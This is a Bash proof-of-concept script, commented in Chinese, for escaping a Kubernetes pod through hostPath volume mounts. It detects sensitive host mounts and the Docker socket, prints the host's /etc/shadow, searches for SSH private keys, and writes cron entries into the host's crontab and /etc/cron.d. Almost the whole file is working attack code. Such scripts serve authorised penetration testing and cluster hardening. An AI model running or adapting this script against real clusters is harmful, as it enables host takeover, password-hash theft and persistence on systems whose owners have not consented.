#!/bin/bash
# =============================================================================
# PoC: hostPath Volume 挂载逃逸
# 场景: Pod 挂载了宿主机敏感目录作为 hostPath volume
# 原理: 通过 hostPath 可直接读写宿主机文件系统
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./hostpath-mount.sh

set -euo pipefail

PROOF_FILE="/tmp/hostpath-escape-proof"
CLEANUP_DONE=0

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
}
trap cleanup EXIT INT TERM

# ==================== 敏感 hostPath 列表 ====================
SENSITIVE_PATHS=(
    "/"
    "/root"
    "/etc"
    "/var/run/docker.sock"
    "/var/lib/kubelet"
    "/var/lib/docker"
    "/proc"
    "/sys"
    "/dev"
    "/var/log"
    "/home"
    "/opt"
    "/usr"
    "/etc/kubernetes"
    "/etc/docker"
    "/var/lib/etcd"
    "/var/run/secrets"
)

# ==================== 检查当前挂载 ====================
check_mounts() {
    log_info "检查当前容器的挂载点..."

    echo ""
    echo "=== 当前挂载信息 ==="

    # 从 /proc/mounts 读取
    while IFS= read -r line; do
        local device mount_point fs_type options
        device=$(echo "$line" | awk '{print $1}')
        mount_point=$(echo "$line" | awk '{print $2}')
        fs_type=$(echo "$line" | awk '{print $3}')
        options=$(echo "$line" | awk '{print $4}')

        # 检查是否为 hostPath 类型
        local is_hostpath=0
        for sensitive in "${SENSITIVE_PATHS[@]}"; do
            if [[ "$device" == "$sensitive" ]] || [[ "$mount_point" == *"$sensitive"* ]]; then
                is_hostpath=1
                break
            fi
        done

        if [[ "$is_hostpath" -eq 1 ]]; then
            log_ok "发现敏感挂载: $device -> $mount_point ($fs_type)"
        fi
    done < /proc/mounts 2>/dev/null

    # 显示完整挂载列表
    log_info "完整挂载列表:"
    mount 2>/dev/null | grep -v "^proc\|^sysfs\|^devpts\|^tmpfs\|^cgroup" | head -n 20 || \
    cat /proc/mounts 2>/dev/null | head -n 20
    echo "====================="
    echo ""
}

# ==================== 检测敏感 hostPath 挂载 ====================
detect_sensitive_mounts() {
    log_info "检测敏感 hostPath 挂载..."

    local found=0

    # 检查 Docker Socket
    for docker_sock in /var/run/docker.sock /run/docker.sock /host/var/run/docker.sock; do
        if [[ -S "$docker_sock" ]]; then
            log_ok "发现 Docker Socket: $docker_sock"
            found=$((found + 1))
        fi
    done

    # 检查宿主机根目录
    for host_root in /host /host-root /rootfs; do
        if [[ -d "$host_root" ]] && [[ -f "$host_root/etc/shadow" ]]; then
            log_ok "发现宿主机根目录: $host_root"
            found=$((found + 1))
        fi
    done

    # 检查 /etc 目录
    for etc_dir in /host/etc /etc_host /mnt/etc; do
        if [[ -d "$etc_dir" ]] && [[ -f "$etc_dir/shadow" ]]; then
            log_ok "发现宿主机 /etc: $etc_dir"
            found=$((found + 1))
        fi
    done

    # 检查 kubelet 目录
    if [[ -d "/var/lib/kubelet" ]] || [[ -d "/host/var/lib/kubelet" ]]; then
        log_ok "发现 kubelet 数据目录"
        found=$((found + 1))
    fi

    # 检查 /proc/sysrq-trigger (可用于重启宿主机)
    if [[ -w "/proc/sysrq-trigger" ]]; then
        log_warn "发现可写的 /proc/sysrq-trigger"
        found=$((found + 1))
    fi

    # 检查 /dev (设备文件)
    if [[ -c "/dev/mem" ]] || [[ -c "/dev/sda" ]]; then
        log_warn "可访问宿主机设备文件"
        found=$((found + 1))
    fi

    # 通过 /proc/self/mountinfo 更精确地检查
    log_info "通过 /proc/self/mountinfo 检查..."
    while IFS= read -r line; do
        local mount_source
        mount_source=$(echo "$line" | awk '{print $4}')
        local mount_point
        mount_point=$(echo "$line" | awk '{print $5}')

        # 检查来源是否是宿主机路径（非 overlay、tmpfs 等）
        if [[ "$mount_source" == "/"* ]] && [[ "$mount_source" != "/dev/"* ]] && \
           [[ "$mount_source" != "overlay" ]] && [[ "$mount_source" != "tmpfs" ]]; then
            log_info "  挂载源: $mount_source -> $mount_point"
        fi
    done < /proc/self/mountinfo 2>/dev/null

    return $found
}

# ==================== 通过挂载点读取宿主机文件 ====================
read_host_files() {
    log_info "通过挂载点读取宿主机文件..."

    local host_paths=("/host" "/host-root" "/rootfs" "/mnt/host" "")
    local shadow_found=0

    for host_root in "${host_paths[@]}"; do
        [[ -z "$host_root" ]] && host_root="/"

        # 遍历挂载点寻找宿主机文件
        for mount_point in $(awk '{print $2}' /proc/mounts 2>/dev/null); do
            # 跳过标准挂载点
            case "$mount_point" in
                /proc|/sys|/dev|/run|/tmp) continue ;;
            esac

            # 尝试读取 shadow
            local shadow_path="$mount_point/etc/shadow"
            if [[ -f "$shadow_path" ]] && [[ -r "$shadow_path" ]]; then
                log_ok "可读取宿主机 shadow: $shadow_path"
                echo ""
                echo "=== 宿主机 /etc/shadow ==="
                cat "$shadow_path" | head -n 5
                echo "==========================="
                echo ""
                shadow_found=1
                break
            fi

            # 尝试读取 SSH 密钥
            for user_home in "$mount_point/root" "$mount_point/home/"*; do
                if [[ -f "$user_home/.ssh/id_rsa" ]]; then
                    log_ok "发现 SSH 私钥: $user_home/.ssh/id_rsa"
                fi
            done
        done

        [[ "$shadow_found" -eq 1 ]] && break
    done

    if [[ "$shadow_found" -eq 1 ]]; then
        echo "hostPath 挂载逃逸成功" > "$PROOF_FILE"
        return 0
    fi

    return 1
}

# ==================== 写入宿主机文件证明 ====================
write_host_files() {
    log_info "尝试写入宿主机文件..."

    # 寻找可写的挂载点
    for mount_point in $(awk '{print $2}' /proc/mounts 2>/dev/null); do
        case "$mount_point" in
            /proc|/sys|/dev|/run) continue ;;
        esac

        # 检查是否可写
        if [[ -w "$mount_point" ]]; then
            log_info "发现可写挂载点: $mount_point"

            # 尝试写入 crontab
            local cron_dir="$mount_point/var/spool/cron/crontabs"
            if [[ -d "$cron_dir" ]] || mkdir -p "$cron_dir" 2>/dev/null; then
                echo "* * * * * echo 'hostPath escape proof' > /tmp/proof" > "$cron_dir/root" 2>/dev/null && \
                log_ok "已写入 crontab (可能需要时间触发)"
            fi

            # 尝试写入 authorized_keys
            local ssh_dir="$mount_point/root/.ssh"
            if [[ -d "$ssh_dir" ]] || mkdir -p "$ssh_dir" 2>/dev/null; then
                if [[ -w "$ssh_dir" ]]; then
                    log_ok "可写入 authorized_keys"
                fi
            fi

            # 尝试写入 /etc/cron.d/
            local etc_cron="$mount_point/etc/cron.d"
            if [[ -d "$etc_cron" ]] && [[ -w "$etc_cron" ]]; then
                echo "* * * * * root echo 'escape' > /tmp/proof" > "$etc_cron/escape" 2>/dev/null && \
                log_ok "已写入 /etc/cron.d/escape"
            fi
        fi
    done
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " hostPath Volume 挂载逃逸 PoC"
    echo "============================================="
    echo ""

    # 检查挂载
    check_mounts

    # 检测敏感挂载
    local sensitive_count
    sensitive_count=$(detect_sensitive_mounts 2>/dev/null) || true

    # 读取宿主机文件
    if read_host_files; then
        log_ok "成功读取宿主机文件!"
    fi

    # 尝试写入
    write_host_files

    echo ""
    log_info "PoC 执行完毕"
    if [[ -f "$PROOF_FILE" ]]; then
        cat "$PROOF_FILE"
    fi
}

main "$@"
